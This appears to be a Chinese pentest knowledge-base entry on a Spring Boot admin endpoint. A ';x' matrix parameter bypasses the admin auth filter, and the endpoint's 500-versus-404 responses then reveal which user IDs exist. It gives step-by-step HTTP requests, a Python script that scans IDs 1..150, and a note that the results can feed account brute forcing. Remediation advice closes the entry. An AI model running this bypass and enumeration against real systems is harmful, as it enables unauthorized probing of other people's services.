# Spring Boot 管理端 PATCH /api;x/admin/users/{userId} 零凭据用户主键存在性枚举

> 机制层（为什么 `/api;x/admin/**` 能跳过 admin 认证过滤器）见同靶 KB：
> `spring-security-semicolon-matrix-param-first-segment-double`
> 同类但不同表的 `apps` 版本见 KB：
> `spring-semicolon-admin-apps-id-patch-existence-oracle-dto-co`
> 本文只讲 `users` 这个 handler：错误码换成了 `40410 user not found`，且 `50000` 与 Long 绑定失败共用，
> 因此**多了一条必做的类型绑定对照**。

## 一句话

`PATCH /api;x/admin/users/{userId}` 在**零凭据**下先按路径 `id` 查 `users` 表，随后才因空 `SecurityContext` 抛 NPE：

- 记录存在 → `HTTP 500 {"code":50000,"message":"internal error","data":null}`
- 记录不存在 → `HTTP 404 {"code":40410,"message":"user not found","data":null}`

两个响应稳定可重复 ⇒ 未授权主键存在性 oracle，可枚举 `users` 表全部真实主键
（实测 `1..39` 中仅 `4` 缺失，共 38 个）。

## 前置条件（缺一不可）

- Spring Boot + **Spring MVC + Tomcat**（WebFlux/Netty 不适用；WebFlux 不解路径段矩阵参数）；
- 管理端鉴权是**路径前缀过滤器**，且已被首段矩阵参数 `;x` 绕过；
- `users/{id}` 的 PATCH handler 内部**没有**方法级 `@PreAuthorize`、也没有身份判空，且先查库后取 SecurityContext；
- 前置 nginx/CDN 不归一化、不拒绝 `;`；
- 客户端原样发送路径：`curl --path-as-is --noproxy '*'`（Windows 用 `curl.exe`），或 python `http.client`；
- PATCH 必须带 `Content-Type: application/json`，否则 body 解析失败统一 `50000`，分叉消失。

## 复现步骤

### 0) 三条 A/B：先证明认证过滤器被绕过

```http
PATCH /api/admin/users/1 HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```

```http
HTTP/1.1 401 Unauthorized
{"code":40110,"message":"auth required","data":null}
```

```http
PATCH /api;x/admin/users/1 HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

若 `/api;x/...` 仍返回 401/40101，说明分号被前置层吃掉、或该实现按归一化路径匹配，**本条不适用**。

### 1) 两发定标：存在 vs 不存在

```http
PATCH /api;x/admin/users/1 HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```
→ `500 {"code":50000,"message":"internal error","data":null}`

```http
PATCH /api;x/admin/users/40 HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```
→ `404 {"code":40410,"message":"user not found","data":null}`

### 2) 类型绑定对照（本条的必做项，`apps` 版没有这个坑）

```http
PATCH /api;x/admin/users/abc HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{}
```
→ `500 {"code":50000,"message":"internal error","data":null}`

`50000` 同时是两件事的返回码：

1. 路径变量绑定 `Long` 失败（`abc`、`1.0`、`1e0`、`0x1`）；
2. 记录已加载、随后空 `SecurityContext` 抛 NPE（真实存在的 id）。

⇒ **不能把 500 单独当"存在"**。判定一律看是否落到 `404/40410`；
扫描时只发纯整数，任何 `401/403/400` 或 404 但不带 `40410` 信封的响应都说明前置层/契约变了，停下来重新定标。

### 3) 区间扫描

实测 `id=1..150`：

| id 范围 | 响应 | 结论 |
|---|---|---|
| `1,2,3,5..39` | 500 `{"code":50000}` | 用户记录存在（38 个） |
| `4` | 404 `{"code":40410,"message":"user not found"}` | 缺失（删除过或跳号） |
| `40..150` | 404 `40410` | 不存在 |
| `0` / `-1` | 404 `40410` | 分叉与 `id<=0` 校验无关 |

最小脚本（`http.client` 保留原始路径，单主机 ≤3 req/s）：

```python
import http.client

TARGET = "<TARGET>"
exists = []
for i in range(1, 151):
    c = http.client.HTTPSConnection(TARGET, 443, timeout=10)
    c.request("PATCH", f"/api;x/admin/users/{i}", body="{}",
              headers={"Content-Type": "application/json",
                       "Accept": "application/json"})
    r = c.getresponse()
    body = r.read(160).decode("utf-8", "replace")
    print(i, r.status, body)
    if r.status == 500 and "50000" in body:
        exists.append(i)
    c.close()
print("exists:", exists)
```

### 4) Actuator 源站佐证（可选）

```http
GET /actuator/metrics/http.server.requests?tag=uri:/api/admin/users/{userId} HTTP/1.1
Host: <TARGET>
```

- `method` 标签出现 `DELETE,PATCH` ⇒ 该路由确实映射了这两个方法；
- `status` 标签出现过 `200/500/404/403`（`200/403` 来自持管理员会话的正常流量）；
- 自己发一次 PATCH 后 `COUNT` 增加 ⇒ 请求确实进了 handler，不是停在过滤器。

## 判据表

| 响应 | 含义 | 动作 |
|---|---|---|
| 500 `{"code":50000}`，纯整数 id | 已进 handler、加载实体后空 SecurityContext NPE | 该 id **存在** |
| 404 `{"code":40410,"message":"user not found"}` | service 判空（已查库） | 该 id **不存在** |
| 404 `{"code":40420,...}` | 同靶 `apps` 那条的分支 | 走错表了，核对路径 |
| 500 `{"code":50000}`，id 非纯整数 | Long 绑定失败 | **不能**判为存在 |
| 401 `40110` / `40101` | 认证/设备过滤器仍在 | `;x` 绕过失效 |
| 404 `{"code":40400}` | 路由不存在 | 不是存在性 oracle |
| 400 / 403 其它 code | 前置层或契约变化 | 重新定标 |

**证伪条件**：存在 id 与不存在 id 返回同构状态码；或 404 不带 `{"code":40410}` 业务信封；或 `;x` 路径直接 401/404。

## 危害边界（实测到此为止，别夸大）

1. **无 PII**：只暴露主键存在性与数量（38 个后台用户）。响应体只有 `code/message/data`，`data` 恒为 `null`。
2. **无读取**：`GET /api;x/admin/users`、`/api;x/admin/users/{id}` 在空 SecurityContext 下同样 500/50000，拿不到用户名、邮箱、手机号、角色。
3. **无写入（未验证成功）**：PATCH 在持久化之前就 NPE；DELETE 方法存在（见 Actuator `method` 标签）但本条未实测其未授权行为，**不要假设可删**。拿到管理员会话后才是真正破坏面。
4. **不可 SQLi**：路径 id 只吃能绑定 `Long` 的形式，其它形态统一落 50000，无法借此注入。

**利用定位**：确认后台账号规模（38 个）、给出主键连续区间与跳号，为"后台账号爆破 / 定向越权 / 取得会话后批量操作"提供输入，省掉盲猜。要拿账号名仍需其它泄露面（如同任务另条登录接口的用户名枚举）。

## 失败时的常见原因

1. 漏 `Content-Type: application/json` → 全 50000，分叉消失。
2. 客户端归一化路径：curl 未加 `--path-as-is`、requests/urllib3 改写路径 → 401/404 假阴性。用 `curl -v` 核对 request line。
3. 把 `500/50000` 直接当"存在"，没做 `abc` / `0` / `-1` 对照 → 把绑定失败或参数校验误判成查库分叉。
4. 把纯 404 当"不存在"，没看是否带 `{"code":40410,"message":"user not found"}` 信封。
5. 走本地代理 / TUN / fake-IP 拿到缓存或拦截页：`--noproxy '*'`、`trust_env=False`。
6. 跨目标套结论：换目标必须重跑「基线 401 / `;x` 非 401 / id=1 vs 一个大 id / `abc`」四条 A/B。

## 修复建议

1. 反向代理 / Tomcat 层统一路径规范化（拒绝含 `;`、重复斜杠、点段的 `/api` 前缀），认证过滤器与路由使用同一规范化路径。
2. `/api/admin/**` 全部 handler 加方法级 `@PreAuthorize`，鉴权**先于**任何数据库查询；`Authentication == null` 时直接 401，不要抛 NPE。
3. 业务不存在与内部错误对外统一：不要用「500 vs 404」泄露记录存在性。
4. 关闭或限制 Actuator（至少 `/actuator/metrics` 不应匿名可读）。